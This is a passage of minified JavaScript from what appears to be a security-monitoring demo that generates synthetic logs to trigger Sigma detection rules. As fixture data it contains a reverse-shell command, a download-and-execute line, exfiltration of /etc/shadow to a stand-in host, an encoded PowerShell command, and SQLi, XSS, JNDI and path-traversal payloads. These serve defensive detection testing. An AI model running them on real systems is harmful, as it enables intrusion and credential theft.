slog.yml":mn,"../../../../../rules/sigma/linux/builtin/syslog/lnx_syslog_susp_named.yml":hn,"../../../../../rules/sigma/linux/builtin/vsftpd/lnx_vsftpd_susp_error_messages.yml":gn,"../../../../../rules/sigma/web/product/apache/web_apache_segfault.yml":_n,"../../../../../rules/sigma/web/product/apache/web_apache_threading_error.yml":vn,"../../../../../rules/sigma/web/product/nginx/web_nginx_core_dump.yml":yn,"../../../../../rules/sigma/web/proxy_generic/proxy_download_susp_dyndns.yml":bn,"../../../../../rules/sigma/web/proxy_generic/proxy_download_susp_tlds_blacklist.yml":xn,"../../../../../rules/sigma/web/proxy_generic/proxy_download_susp_tlds_whitelist.yml":Sn,"../../../../../rules/sigma/web/proxy_generic/proxy_downloadcradle_webdav.yml":Cn,"../../../../../rules/sigma/web/proxy_generic/proxy_f5_tm_utility_bash_api_request.yml":wn,"../../../../../rules/sigma/web/proxy_generic/proxy_hello_world_user_agent.yml":Tn,"../../../../../rules/sigma/web/proxy_generic/proxy_hktl_baby_shark_default_agent_url.yml":En,"../../../../../rules/sigma/web/proxy_generic/proxy_hktl_cobalt_strike_malleable_c2_requests.yml":Dn,"../../../../../rules/sigma/web/proxy_generic/proxy_hktl_empire_ua_uri_patterns.yml":On,"../../../../../rules/sigma/web/proxy_generic/proxy_pua_advanced_ip_scanner_update_check.yml":kn,"../../../../../rules/sigma/web/proxy_generic/proxy_pwndrop.yml":An,"../../../../../rules/sigma/web/proxy_generic/proxy_raw_paste_service_access.yml":jn,"../../../../../rules/sigma/web/proxy_generic/proxy_susp_flash_download_loc.yml":Mn,"../../../../../rules/sigma/web/proxy_generic/proxy_susp_ipfs_cred_harvest.yml":Nn,"../../../../../rules/sigma/web/proxy_generic/proxy_telegram_api.yml":Pn,"../../../../../rules/sigma/web/proxy_generic/proxy_ua_apt.yml":Fn,"../../../../../rules/sigma/web/proxy_generic/proxy_ua_base64_encoded.yml":In,"../../../../../rules/sigma/web/proxy_generic/proxy_ua_bitsadmin_susp_ip.yml":Ln,"../../../../../rules/sigma/web/proxy_generic/proxy_ua_bitsadmin_susp_tld.yml":Rn,"../../../../../rules/sigma/web/proxy_generic/proxy_ua_cryptominer.yml":zn,"../../../../../rules/sigma/web/proxy_generic/proxy_ua_empty.yml":Bn,"../../../../../rules/sigma/web/proxy_generic/proxy_ua_frameworks.yml":Vn,"../../../../../rules/sigma/web/proxy_generic/proxy_ua_hacktool.yml":Hn,"../../../../../rules/sigma/web/proxy_generic/proxy_ua_malware.yml":Un,"../../../../../rules/sigma/web/proxy_generic/proxy_ua_powershell.yml":Wn,"../../../../../rules/sigma/web/proxy_generic/proxy_ua_rclone.yml":Gn,"../../../../../rules/sigma/web/proxy_generic/proxy_ua_susp.yml":Kn,"../../../../../rules/sigma/web/proxy_generic/proxy_ua_susp_base64.yml":qn,"../../../../../rules/sigma/web/proxy_generic/proxy_webdav_external_execution.yml":Jn,"../../../../../rules/sigma/web/webserver_generic/web_f5_tm_utility_bash_api_request.yml":Yn,"../../../../../rules/sigma/web/webserver_generic/web_iis_tilt_shortname_scan.yml":Xn,"../../../../../rules/sigma/web/webserver_generic/web_java_payload_in_access_logs.yml":Zn,"../../../../../rules/sigma/web/webserver_generic/web_jndi_exploit.yml":Qn,"../../../../../rules/sigma/web/webserver_generic/web_path_traversal_exploitation_attempt.yml":$n,"../../../../../rules/sigma/web/webserver_generic/web_source_code_enumeration.yml":er,"../../../../../rules/sigma/web/webserver_generic/web_sql_injection_in_access_logs.yml":tr,"../../../../../rules/sigma/web/webserver_generic/web_ssti_in_access_logs.yml":nr,"../../../../../rules/sigma/web/webserver_generic/web_susp_useragents.yml":rr,"../../../../../rules/sigma/web/webserver_generic/web_susp_windows_path_uri.yml":ir,"../../../../../rules/sigma/web/webserver_generic/web_webshell_regeorg.yml":ar,"../../../../../rules/sigma/web/webserver_generic/web_win_webshells_in_access_logs.yml":or,"../../../../../rules/sigma/web/webserver_generic/web_xss_in_access_logs.yml":sr,"../../../../../rules/sigma/windows/process_creation/proc_creation_win_certutil_download.yml":cr,"../../../../../rules/sigma/windows/process_creation/proc_creation_win_conhost_legacy_option.yml":lr,"../../../../../rules/sigma/windows/process_creation/proc_creation_win_hktl_mimikatz_command_line.yml":ur,"../../../../../rules/sigma/windows/process_creation/proc_creation_win_mshta_susp_execution.yml":dr,"../../../../../rules/sigma/windows/process_creation/proc_creation_win_net_user_add.yml":fr,"../../../../../rules/sigma/windows/process_creation/proc_creation_win_office_spawn_exe_from_users_directory.yml":pr,"../../../../../rules/sigma/windows/process_creation/proc_creation_win_powershell_base64_encoded_cmd.yml":mr,"../../../../../rules/sigma/windows/process_creation/proc_creation_win_regsvr32_susp_parent.yml":hr,"../../../../../rules/sigma/windows/process_creation/proc_creation_win_rundll32_susp_activity.yml":gr});function jr(e){return Ar[`../../../../../${e}`]}var Mr={"rules/sigma/linux/builtin/guacamole/lnx_guacamole_susp_guacamole.yml":`logsource:unrouted (service guacamole has no parser)`,"rules/sigma/web/webserver_generic/web_iis_tilt_shortname_scan.yml":`regex:not-re2 (lookaround in |re pattern)`},Nr=new Set([`rules/sigma/linux/builtin/lnx_apt_equationgroup_lnx.yml`]);function Pr(e){let t=[],r=new Map;for(let i of Sr){let a=n(i.tags),o=i.type===`sigma`?`centinela`:`correlation`;t.push({id:i.id,name:i.name,title:i.title,description:i.description,type:i.type,level:i.level,status:`experimental`,author:`DavidRamPari`,references:[],date:`2026-10-25`,modified:null,tags:i.tags,techniques:a,tactics:e.tacticsFor(a),logsource:i.logsource,falsepositives:i.falsepositives,origin:`centinela`,path:`rules/${o}/${i.name}.yml`,url:null,license:`MIT`,supported:!0,unsupportedReason:null,buildingBlock:i.buildingBlock,enabled:!0}),r.set(i.id,Cr(i))}for(let i of wr){let a=n(i.tags),o=Mr[i.path]??null;t.push({id:i.id,name:i.name,title:i.title,description:i.description,type:`sigma`,level:i.level,status:i.status,author:i.author,references:i.references,date:i.date,modified:i.modified,tags:i.tags,techniques:a,tactics:e.tacticsFor(a),logsource:i.logsource,falsepositives:i.falsepositives,origin:`sigmahq`,path:i.path,url:`https://github.com/SigmaHQ/sigma/blob/${Tr}/rules/${i.path.slice(12)}`,license:`DRL-1.1`,supported:o===null,unsupportedReason:o,buildingBlock:!1,enabled:!Nr.has(i.path)}),r.set(i.id,jr(i.path)??`# Source of ${i.path} not bundled\n`)}return{rules:t,sources:r}}var Fr=-5*Dr,Ir=[`Jan`,`Feb`,`Mar`,`Apr`,`May`,`Jun`,`Jul`,`Aug`,`Sep`,`Oct`,`Nov`,`Dec`];function Lr(e){let t=new Date(e+Fr),n=(e,t=2)=>String(e).padStart(t,`0`);return{date:`${t.getUTCFullYear()}-${n(t.getUTCMonth()+1)}-${n(t.getUTCDate())}`,time:`${n(t.getUTCHours())}:${n(t.getUTCMinutes())}:${n(t.getUTCSeconds())}`,micros:`${n(t.getUTCMilliseconds(),3)}000`,clfDate:`${n(t.getUTCDate())}/${Ir[t.getUTCMonth()]??`Jan`}/${t.getUTCFullYear()}`}}function S(e){return e.length>8192?e.slice(0,ee):e}function C(e){let t={};for(let[n,r]of Object.entries(e))r!==void 0&&(t[n]=typeof r==`string`?S(r):r);return t}var Rr=class{rng;now;events=[];pid=1200;constructor(e,t){this.rng=e,this.now=t}push(e,t){let n={id:yr(t,this.rng),ingestedAt:new Date(Math.min(this.now,t+b(this.rng,1,20)*1e3)).toISOString(),...e};return this.events.push(n),n}auth(e){let t=e.program,n=this.pid+=b(this.rng,1,40),r=Lr(e.ts),i=`${r.date}T${r.time}.${r.micros}-05:00 ${e.host} ${t}[${n}]: ${e.text}`,a=t===`sshd`||t===`sudo`?[{product:`linux`,service:t},{product:`linux`,service:`auth`}]:[{product:`linux`,service:`auth`}];return this.push({ts:new Date(e.ts).toISOString(),source:`linux_auth`,host:e.host,logsources:a,category:e.category,action:e.action,outcome:e.outcome,...e.user===void 0?{}:{user:S(e.user)},...e.ip===void 0?{}:{srcIp:e.ip},...e.port===void 0?{}:{srcPort:e.port},message:S(i),fields:C({"event.action":e.action,"event.outcome":e.outcome,"event.category":e.category,"host.name":e.host,"process.name":t,"process.pid":n,"user.name":e.user,"source.ip":e.ip,"source.port":e.port,...e.fields})},e.ts)}sshFailure(e,t,n,r,i=!1){let a=b(this.rng,3e4,65e3);return this.auth({ts:e,host:t,program:`sshd`,text:`Failed password for ${i?`invalid user `:``}${n} from ${r} port ${a} ssh2`,action:`ssh_login`,outcome:`failure`,category:`authentication`,user:n,ip:r,port:a,fields:{"ssh.method":`password`,"ssh.invalid_user":i}})}sshSuccess(e,t,n,r,i=`publickey`){let a=b(this.rng,3e4,65e3),o=i===`publickey`?` ssh2: ED25519 SHA256:${`k`.repeat(8)}`:` ssh2`;return this.auth({ts:e,host:t,program:`sshd`,text:`Accepted ${i} for ${n} from ${r} port ${a}${o}`,action:`ssh_login`,outcome:`success`,category:`authentication`,user:n,ip:r,port:a,fields:{"ssh.method":i}})}sudo(e,t,n,r,i=`root`){return this.auth({ts:e,host:t,program:`sudo`,text:`${n} : TTY=pts/0 ; PWD=/home/${n} ; USER=${i} ; COMMAND=${r}`,action:`sudo_command`,outcome:`success`,category:`process`,user:n,fields:{"sudo.command":r,"sudo.target_user":i,"sudo.tty":`pts/0`,"sudo.pwd":`/home/${n}`}})}web(e){let t=e.server??`nginx`,n=e.method??`GET`,r=e.bytes??b(this.rng,300,24e3),i=Lr(e.ts),a=e.query===void 0?e.path:`${e.path}?${e.query}`,o=e.referer??`-`,s=`${e.ip} - - [${i.clfDate}:${i.time} -0500] "${n} ${a} HTTP/1.1" ${e.status} ${r} "${o}" "${e.ua}"`,c=e.status<400?`success`:`failure`;return this.push({ts:new Date(e.ts).toISOString(),source:t===`nginx`?`nginx_access`:`apache_access`,host:e.host,logsources:[{category:`webserver`},{service:t}],category:`web`,action:`http_request`,outcome:c,srcIp:e.ip,message:S(s),fields:C({"event.action":`http_request`,"event.outcome":c,"event.category":`web`,"host.name":e.host,"source.ip":e.ip,"c-ip":e.ip,"cs-method":n,"cs-uri-stem":e.path,"cs-uri-query":e.query,"cs-version":`HTTP/1.1`,"sc-status":e.status,"sc-bytes":r,"cs-referer":e.referer,"cs-user-agent":e.ua,"http.request.method":n,"url.path":e.path,"url.query":e.query,"url.original":a,"http.response.status_code":e.status,"http.response.body.bytes":r,"http.request.referrer":e.referer,"user_agent.original":e.ua,"http.version":`1.1`})},e.ts)}sysmon(e){let t=new Date(e.ts).toISOString(),n=e.image.split(`\\`).pop()??e.image,r={Image:e.image,CommandLine:e.commandLine,OriginalFileName:e.originalFileName??n.toUpperCase(),ParentImage:e.parentImage,ParentCommandLine:e.parentCommandLine,User:e.user,IntegrityLevel:e.integrityLevel??`Medium`,CurrentDirectory:`C:\\Users\\public\\`},i=JSON.stringify({EventID:1,Computer:e.host,UtcTime:t.replace(`T`,` `).replace(`Z`,``),...r});return this.push({ts:t,source:`sysmon`,host:e.host,logsources:[{product:`windows`,category:`process_creation`}],category:`process`,action:`process_start`,outcome:`success`,user:e.user,message:S(i),fields:C({"event.action":`process_start`,"event.outcome":`success`,"event.category":`process`,"host.name":e.host,"process.name":n,"user.name":e.user,...r})},e.ts)}windowsLogon(e){let t=new Date(e.ts).toISOString(),n=e.success?4624:4625,r=e.success?`success`:`failure`,i={TargetUserName:e.user,TargetDomainName:e.host,LogonType:`3`,AuthenticationPackageName:`NTLM`,IpAddress:e.ip,IpPort:String(b(this.rng,49152,65535)),...e.success?{}:{Status:`0xc000006d`,SubStatus:`0xc000006a`}},a=`Microsoft-Windows-Security-Auditing`,o=JSON.stringify({Event:{System:{Provider:{"#attributes":{Name:a}},EventID:n,Channel:`Security`,Computer:e.host,TimeCreated:{"#attributes":{SystemTime:t}}},EventData:i}});return this.push({ts:t,source:`windows_event`,host:e.host,logsources:[{product:`windows`,service:`security`}],category:`authentication`,action:`windows_logon`,outcome:r,user:e.user,srcIp:e.ip,srcPort:Number(i.IpPort),message:S(o),fields:C({"event.action":`windows_logon`,"event.outcome":r,"event.category":`authentication`,"event.code":String(n),"event.provider":a,"winlog.channel":`Security`,"host.name":e.host,"user.name":e.user,"source.ip":e.ip,EventID:n,Provider_Name:a,Channel:`Security`,Computer:e.host,...i})},e.ts)}syslogMessage(e){let t=new Date(e.ts).toISOString(),n=`<78>${t.slice(0,19)}Z ${e.host} CRON[${e.pid}]: (root) CMD (${e.command})`;return this.push({ts:t,source:`syslog`,host:e.host,logsources:[{product:`linux`,service:`cron`},{product:`linux`,service:`syslog`}],category:`other`,action:`other`,outcome:`unknown`,message:S(n),fields:C({"event.action":`other`,"event.outcome":`unknown`,"event.category":`other`,"host.name":e.host,"process.name":`CRON`,"process.pid":e.pid,"log.syslog.priority":78,"log.syslog.facility.code":9,"log.syslog.facility.name":`cron`,"log.syslog.severity.code":6,"log.syslog.severity.name":`informational`,"log.syslog.hostname":e.host,"log.syslog.appname":`CRON`,"log.syslog.procid":String(e.pid),"syslog.product":`linux`,"syslog.transport":`tls`,"syslog.peer":e.peer})},e.ts)}sysmonLinuxProcess(e){let t=new Date(e.ts).toISOString(),n={RuleName:`-`,UtcTime:`${t.slice(0,10)} ${t.slice(11,23)}`,ProcessId:String(e.pid),Image:e.image,CommandLine:e.commandLine,CurrentDirectory:`/opt/inventario`,User:e.user,ParentImage:e.parentImage,ParentCommandLine:e.parentCommandLine.replace(/ .*$/,``)},r=`<Event><System><Provider Name="Linux-Sysmon"/><EventID>1</EventID><Channel>Linux-Sysmon/Operational</Channel><Computer>${e.host}</Computer></System><EventData>${Object.entries(n).map(([e,t])=>`<Data Name="${e}">${t}</Data>`).join(``)}</EventData></Event>`,i=e.image.slice(e.image.lastIndexOf(`/`)+1);return this.push({ts:t,source:`sysmon_linux`,host:e.host,logsources:[{product:`linux`,category:`process_creation`},{product:`linux`,service:`sysmon`}],category:`process`,action:`process_start`,outcome:`success`,user:e.user,message:S(`${t.slice(0,19)}-05:00 ${e.host} sysmon: ${r}`),fields:C({"event.action":`process_start`,"event.outcome":`success`,"event.category":`process`,"event.code":`1`,"event.provider":`Linux-Sysmon`,"host.name":e.host,"user.name":e.user,"process.executable":e.image,"process.name":i,"process.pid":e.pid,"process.command_line":e.commandLine,"process.parent.executable":e.parentImage,"process.parent.command_line":e.parentCommandLine,[ie]:n.ParentCommandLine,EventID:1,Provider_Name:`Linux-Sysmon`,Channel:`Linux-Sysmon/Operational`,Computer:e.host,...n,ParentCommandLine:e.parentCommandLine})},e.ts)}journaldSsh(e){let t=new Date(e.ts).toISOString(),n=`Accepted publickey for ${e.user} from ${e.ip} port 51022 ssh2`;return this.push({ts:t,source:`journald`,host:e.host,logsources:[{product:`linux`,service:`sshd`},{product:`linux`,service:`auth`}],category:`authentication`,action:`ssh_login`,outcome:`success`,user:e.user,srcIp:e.ip,srcPort:51022,message:n,fields:C({"event.action":`ssh_login`,"event.outcome":`success`,"event.category":`authentication`,"host.name":e.host,"user.name":e.user,"source.ip":e.ip,"source.port":51022,"process.name":`sshd`,"process.pid":e.pid,"log.syslog.facility.code":4,"log.syslog.facility.name":`auth`,"log.syslog.severity.code":6,"log.syslog.severity.name":`informational`,"journald.process.name":`sshd`,"journald.process.executable":`/usr/sbin/sshd`,"systemd.unit":`ssh.service`,"systemd.transport":`syslog`,"ssh.method":`publickey`,"ssh.invalid_user":!1})},e.ts)}m365SigninFailure(e){let t=new Date(e.ts).toISOString(),n={CreationTime:t.slice(0,19),Id:`00000000-0000-4000-9000-00000000a001`,Operation:`UserLoginFailed`,OrganizationId:`00000000-0000-4000-8000-00000000aaaa`,RecordType:15,ResultStatus:`Failed`,UserType:0,Workload:`AzureActiveDirectory`,UserId:e.user,ActorIpAddress:e.ip,ErrorNumber:`50126`,LogonError:`InvalidUserNameOrPassword`};return this.push({ts:t,source:`m365_audit`,host:e.connector,logsources:[{product:`m365`,service:`audit`}],category:`authentication`,action:`m365_signin`,outcome:`failure`,user:e.user,srcIp:e.ip,message:S(JSON.stringify(n)),fields:C({"event.action":`m365_signin`,"event.outcome":`failure`,"event.category":`authentication`,"host.name":e.connector,"user.name":e.user,"source.ip":e.ip,"event.provider":`AzureActiveDirectory`,"event.code":`15`,...n})},e.ts)}fortigateVpnLoginFail(e){let t=new Date(e.ts).toISOString(),n=t.slice(0,10),r=t.slice(11,19),i=`<185>date=${n} time=${r} devname="${e.host}" devid="FGT60FTK00000001" tz="+0000" logid="0101039426" type="event" subtype="vpn" level="alert" vd="root" logdesc="SSL VPN login fail" action="ssl-login-fail" tunneltype="ssl-web" tunnelid=0 remip=${e.ip} user="${e.user}" group="N/A" reason="sslvpn_login_unknown_user" msg="SSL user failed to logged in"`;return this.push({ts:t,source:`fortigate`,host:e.host,logsources:[{product:`fortigate`,service:`event`}],category:`authentication`,action:`vpn_login`,outcome:`failure`,user:e.user,srcIp:e.ip,message:S(i),fields:C({"event.action":`vpn_login`,"event.outcome":`failure`,"event.category":`authentication`,"host.name":e.host,"user.name":e.user,"source.ip":e.ip,date:n,time:r,devname:e.host,devid:`FGT60FTK00000001`,tz:`+0000`,logid:`0101039426`,type:`event`,subtype:`vpn`,level:`alert`,vd:`root`,logdesc:`SSL VPN login fail`,action:`ssl-login-fail`,tunneltype:`ssl-web`,tunnelid:`0`,remip:e.ip,user:e.user,group:`N/A`,reason:`sslvpn_login_unknown_user`,msg:`SSL user failed to logged in`,"observer.vendor":`Fortinet`,"observer.product":`FortiGate`,"observer.name":e.host,"observer.serial_number":`FGT60FTK00000001`,"log.syslog.priority":185,"log.syslog.facility.code":23,"log.syslog.facility.name":`local7`,"log.syslog.severity.code":1,"log.syslog.severity.name":`alert`,"syslog.transport":`udp`,"syslog.peer":e.peer})},e.ts)}},zr=[`ana.quispe`,`luis.mamani`,`sofia.rojas`,`diego.huaman`],Br=[`Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0 Safari/537.36`,`Mozilla/5.0 (iPhone; CPU iPhone OS 18_0 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.0 Mobile/15E148 Safari/604.1`,`Mozilla/5.0 (X11; Linux x86_64; rv:131.0) Gecko/20100101 Firefox/131.0`],Vr=`Mozilla/5.0 (compatible; ExampleBot/2.1; +https://bot.example/info)`,Hr=[`/`,`/products/1042`,`/products/2210`,`/cart`,`/static/app.js`,`/static/site.css`,`/search?q=zapatillas`];function Ur(e,t,n,r,i){for(let a=0;a<i;a+=1){let i=n+Math.floor(t()*(r-n)),a=t();if(a<.18){let n=x(t,zr),r=`10.20.1.${b(t,10,60)}`;e.sshSuccess(i,`bastion-01`,n,r),e.auth({ts:i+1e3,host:`bastion-01`,program:`sshd`,text:`pam_unix(sshd:session): session opened for user ${n}(uid=${b(t,1001,1010)}) by (uid=0)`,action:`session_opened`,outcome:`success`,category:`session`,user:n,fields:{"session.service":`sshd`}})}else if(a<.3)e.auth({ts:i,host:x(t,[`db-01`,`bastion-01`]),program:`CRON`,text:`pam_unix(cron:session): session opened for user root(uid=0) by (uid=0)`,action:`session_opened`,outcome:`success`,category:`session`,user:`root`,fields:{"session.service":`cron`}});else if(a<.38){let n=x(t,zr);e.sudo(i,x(t,[`db-01`,`bastion-01`]),n,x(t,[`/usr/bin/apt update`,`/usr/bin/systemctl restart nginx`,`/usr/bin/journalctl -u ssh`]))}else if(a<.42){let n=x(t,zr);e.sshFailure(i,`bastion-01`,n,`10.20.1.${b(t,10,60)}`)}else if(a<.46)e.web({ts:i,host:`intranet-01`,server:`apache`,ip:`10.20.2.${b(t,10,90)}`,path:x(t,[`/wiki/`,`/wiki/Onboarding`,`/reports/q3.pdf`]),status:x(t,[200,200,304]),ua:x(t,Br)});else if(a<.52)e.web({ts:i,host:x(t,[`web-01`,`web-02`]),ip:`198.18.${b(t,0,3)}.${b(t,1,254)}`,path:`/robots.txt`,status:200,ua:Vr});else if(a<.56)e.web({ts:i,host:x(t,[`web-01`,`web-02`]),ip:`198.18.${b(t,0,3)}.${b(t,1,254)}`,path:`/favicon.ico`,status:404,ua:x(t,Br)});else{let[n=`/`,r]=x(t,Hr).split(`?`);e.web({ts:i,host:x(t,[`web-01`,`web-02`]),ip:`198.18.${b(t,0,3)}.${b(t,1,254)}`,path:n,...r===void 0?{}:{query:r},status:200,referer:t()<.5?`https://andes-retail.example/`:void 0,ua:x(t,Br)})}}}function Wr(e,t){let n=e.find(e=>e.name===t||e.path.endsWith(`/${t}.yml`));if(!n)throw Error(`fixture rule not found: ${t}`);return n}function Gr(e){return[...new Set(e.filter(e=>e!==void 0))]}function Kr(e,t,n){let r=Wr(t,n.ruleRef),i=[...n.events].sort((e,t)=>e.ts.localeCompare(t.ts)),a=i[0],o=i[i.length-1];if(!a||!o)throw Error(`alert without events: ${n.ruleRef}`);let s=Gr(i.map(e=>e.host)),c=Gr(i.map(e=>e.srcIp)),l=Gr(i.map(e=>e.user)),u=s.length===1?s[0]??null:null,d=c[0]??l[0]??``,f=r.type===`correlation`?n.groupKey??`source.ip=${c[0]??``}`:null,p=f?`${r.id}|${f}`:`${r.id}|${u??``}|${d}`,m=n.status??`new`,h=Date.parse(o.ts)+b(e,2,30)*1e3,ee=m===`new`?h:h+b(e,10,90)*Er;return{alert:{id:yr(h,e),ruleId:r.id,ruleTitle:r.title,ruleType:r.type,level:r.level,status:m,resolution:m===`closed`?n.resolution??`true_positive`:null,note:n.note??null,dedupKey:p,groupKey:f,host:u,techniques:r.techniques,tactics:r.tactics,entities:{ips:c,users:l,hosts:s},firstSeen:a.ts,lastSeen:o.ts,count:n.count??1,author:r.author,ruleUrl:r.url,license:r.license,createdAt:new Date(h).toISOString(),updatedAt:new Date(ee).toISOString()},eventIds:i.map(e=>e.id)}}var w={script:`<script>alert(document.cookie)<\/script>`,img:`<img src=x onerror=alert(1)>`,sqli:`' OR 1=1--`},qr=(e,t)=>e;function Jr({seed:e=42,now:t=Date.now(),ordinary:n={today:150,before:6}}={}){let r=_r(e),i=st(Bt),{rules:a,sources:o}=Pr(i),s=new Rr(r,t),c=e=>t-e*Er,l=[],u=e=>l.push(Kr(r,a,e));Ur(s,r,t-24*Dr,t-Er,n.today),Ur(s,r,t-144*Dr,t-25*Dr,5*n.before),u({ruleRef:`centinela-ssh-bruteforce`,events:Array.from({length:12},(e,t)=>s.sshFailure(c(95)+t*9e3,`bastion-01`,t%2==0?`root`:`admin`,`203.0.113.45`)),groupKey:`source.ip=203.0.113.45,host.name=bastion-01`}),u({ruleRef:`centinela-ssh-password-spraying`,events:[`oracle`,`test`,`guest`,`ubuntu`,`postgres`,`git`,`jenkins`,`ftp`,`backup`,`support`].map((e,t)=>s.sshFailure(c(180)+t*48e3,`bastion-01`,e,`198.51.100.23`,!0)),groupKey:`source.ip=198.51.100.23`});let d=Array.from({length:10},(e,t)=>s.sshFailure(c(300)+t*15e3,`bastion-01`,`deploy`,`203.0.113.77`)),f=s.sshSuccess(c(296),`bastion-01`,`deploy`,`203.0.113.77`,`password`);u({ruleRef:`centinela-ssh-bruteforce`,events:d,status:`acknowledged`,groupKey:`source.ip=203.0.113.77,host.name=bastion-01`}),u({ruleRef:`centinela-ssh-bruteforce-success`,events:[...d,f],groupKey:`source.ip=203.0.113.77`}),u({ruleRef:`lnx_shell_susp_commands`,events:[s.sudo(c(292),`bastion-01`,`deploy`,`/usr/bin/sh -c cd /tmp; wget http://203.0.113.77/x; chmod +x x`)]}),u({ruleRef:`lnx_shell_susp_rev_shells`,events:[s.sudo(c(291),`bastion-01`,`deploy`,`/usr/bin/bash -c bash -i >& /dev/tcp/203.0.113.77/4444 0>&1`)]});let p=s.auth({ts:c(289),host:`bastion-01`,program:`useradd`,text:`new user: name=backup2, UID=1007, GID=27, home=/home/backup2, shell=/bin/bash, from=/dev/pts/0`,action:`user_created`,outcome:`success`,category:`iam`,user:`backup2`,fields:{"user.id":`1007`,"group.id":`27`}}),m=s.auth({ts:c(288),host:`bastion-01`,program:`usermod`,text:`add 'backup2' to group 'sudo'`,action:`user_added_to_group`,outcome:`success`,category:`iam`,user:`backup2`,fields:{"group.name":`sudo`}});u({ruleRef:`lnx_privileged_user_creation`,events:[p]}),u({ruleRef:`centinela-user-created`,events:[p]}),u({ruleRef:`centinela-user-added-to-privileged-group`,events:[m]}),u({ruleRef:`centinela-privileged-account-created`,events:[p,m],groupKey:`user.name=backup2,host.name=bastion-01`}),u({ruleRef:`lnx_file_copy`,events:[s.sudo(c(286),`bastion-01`,`deploy`,`/usr/bin/scp /etc/shadow deploy@203.0.113.77:/tmp/`)]}),u({ruleRef:`centinela-sudo-user-not-in-sudoers`,events:[0,1,2].map(e=>s.auth({ts:c(420)+e*2e4,host:`db-01`,program:`sudo`,text:`intern : user NOT in sudoers ; TTY=pts/1 ; PWD=/home/intern ; USER=root ; COMMAND=/usr/bin/cat /etc/shadow`,action:`sudo_not_in_sudoers`,outcome:`failure`,category:`iam`,user:`intern`,fields:{"sudo.command":`/usr/bin/cat /etc/shadow`,"sudo.target_user":`root`}})),status:`acknowledged`,count:3,note:`Asked the intern team lead to confirm.`}),u({ruleRef:`centinela-sudo-auth-failure`,events:[s.auth({ts:c(500),host:`db-01`,program:`sudo`,text:`ana.quispe : 1 incorrect password attempt ; TTY=pts/0 ; PWD=/home/ana.quispe ; USER=root ; COMMAND=/usr/bin/apt upgrade`,action:`sudo_auth_failure`,outcome:`failure`,category:`authentication`,user:`ana.quispe`,fields:{"sudo.command":`/usr/bin/apt upgrade`,"sudo.failed_attempts":1}})],status:`closed`,resolution:`benign`,note:`Password typo during maintenance.`});let h=[`Mozilla/5.00 (Nikto/2.5.0) (Evasions:None) (Test:000001)`,`gobuster/3.6`],ee=Array.from({length:24},(e,t)=>s.web({ts:c(240)+t*6e3,host:`web-01`,ip:`192.0.2.10`,path:x(r,[`/admin/`,`/.git/config`,`/backup.zip`,`/phpmyadmin/`,`/server-status`,`/.env`,`/wp-admin/`]),status:404,ua:h[t%2]??`gobuster/3.6`})),te=s.web({ts:c(238),host:`web-01`,ip:`192.0.2.10`,path:`/${`A`.repeat(9e3)}`,status:414,ua:`gobuster/3.6`});u({ruleRef:`web_susp_useragents`,events:ee.slice(0,6),count:6}),u({ruleRef:`centinela-web-scanning-burst`,events:[...ee,te],groupKey:`source.ip=192.0.2.10,host.name=web-01`}),u({ruleRef:`web_sql_injection_in_access_logs`,events:[`id=1%20UNION%20ALL%20SELECT%20NULL,NULL,NULL--`,`id=%271%27%3D%271`,`id=1${w.sqli}`,`id=1%20UNION%20ALL%20SELECT%20username,password%20FROM%20users--`].map((e,t)=>s.web({ts:c(232)+t*4e3,host:`web-01`,ip:`192.0.2.10`,path:`/products`,query:e,status:t%2?500:200,ua:`sqlmap/1.8#stable (https://sqlmap.example)`})),count:4}),u({ruleRef:`web_path_traversal_exploitation_attempt`,events:[s.web({ts:c(150),host:`web-02`,ip:`198.51.100.61`,path:`/download`,query:`file=../../../../etc/passwd`,status:400,ua:`curl/8.5.0`}),s.web({ts:c(149),host:`web-02`,ip:`198.51.100.61`,path:`/download`,query:`file=..%252f..%252f..%252fetc%252fpasswd`,status:400,ua:`curl/8.5.0`})],count:2}),u({ruleRef:`web_jndi_exploit`,events:[s.web({ts:c(130),host:`web-02`,ip:`203.0.113.99`,path:`/`,status:200,ua:"${jndi:ldap://203.0.113.99:1389/Basic/Command/Base64/aWQ=}"})]}),u({ruleRef:`web_xss_in_access_logs`,events:[s.web({ts:c(70),host:`web-02`,ip:`192.0.2.44`,path:`/search`,query:`q=${w.script}`,status:200,ua:x(r,Br),referer:w.img})]}),u({ruleRef:`web_win_webshells_in_access_logs`,events:[`cmd=whoami`,`cmd=net+user`].map((e,t)=>s.web({ts:c(60)+t*3e4,host:`web-01`,ip:`203.0.113.77`,path:`/uploads/img.php`,query:e,status:200,ua:`python-requests/2.32.3`})),status:`acknowledged`,count:2}),u({ruleRef:`web_ssti_in_access_logs`,events:[s.web({ts:c(640),host:`web-01`,ip:`10.20.3.15`,path:`/search`,query:`q=%7B%7B7*7%7D%7D`,status:200,ua:x(r,Br)})],status:`closed`,resolution:`false_positive`,note:`Internal QA test of the search template.`}),u({ruleRef:`centinela-ssh-bruteforce`,events:[w.img,w.sqli,`root`,w.script,`admin`,`root`,`admin`,`root`,`admin`,`root`].map((e,t)=>s.sshFailure(c(700)+t*7e3,`bastion-01`,e,`192.0.2.66`,t%2==0)),status:`closed`,resolution:`true_positive`,note:`Blocked 192.0.2.66 at the firewall.`,groupKey:`source.ip=192.0.2.66,host.name=bastion-01`});let ne={parentImage:`C:\\Windows\\explorer.exe`,parentCommandLine:`C:\\Windows\\Explorer.EXE`},g=(e,t,n,r=ne,i)=>s.sysmon({ts:c(e),host:`WS-0142`,user:`ANDES\\m.condori`,image:t,commandLine:n,...r,...i?{integrityLevel:i}:{}}),re={parentImage:`C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE`,parentCommandLine:`"WINWORD.EXE" /n "C:\\Users\\m.condori\\Downloads\\factura.docm"`};u({ruleRef:`proc_creation_win_office_spawn_exe_from_users_directory`,events:[g(45,`C:\\Users\\m.condori\\AppData\\Roaming\\update.exe`,`C:\\Users\\m.condori\\AppData\\Roaming\\update.exe`,re)]}),u({ruleRef:`proc_creation_win_powershell_base64_encoded_cmd`,events:[g(44,`C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe`,`powershell.exe -NoP -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAKQA=`,re)]}),u({ruleRef:`proc_creation_win_certutil_download`,events:[g(43,`C:\\Windows\\System32\\certutil.exe`,`certutil.exe -urlcache -split -f 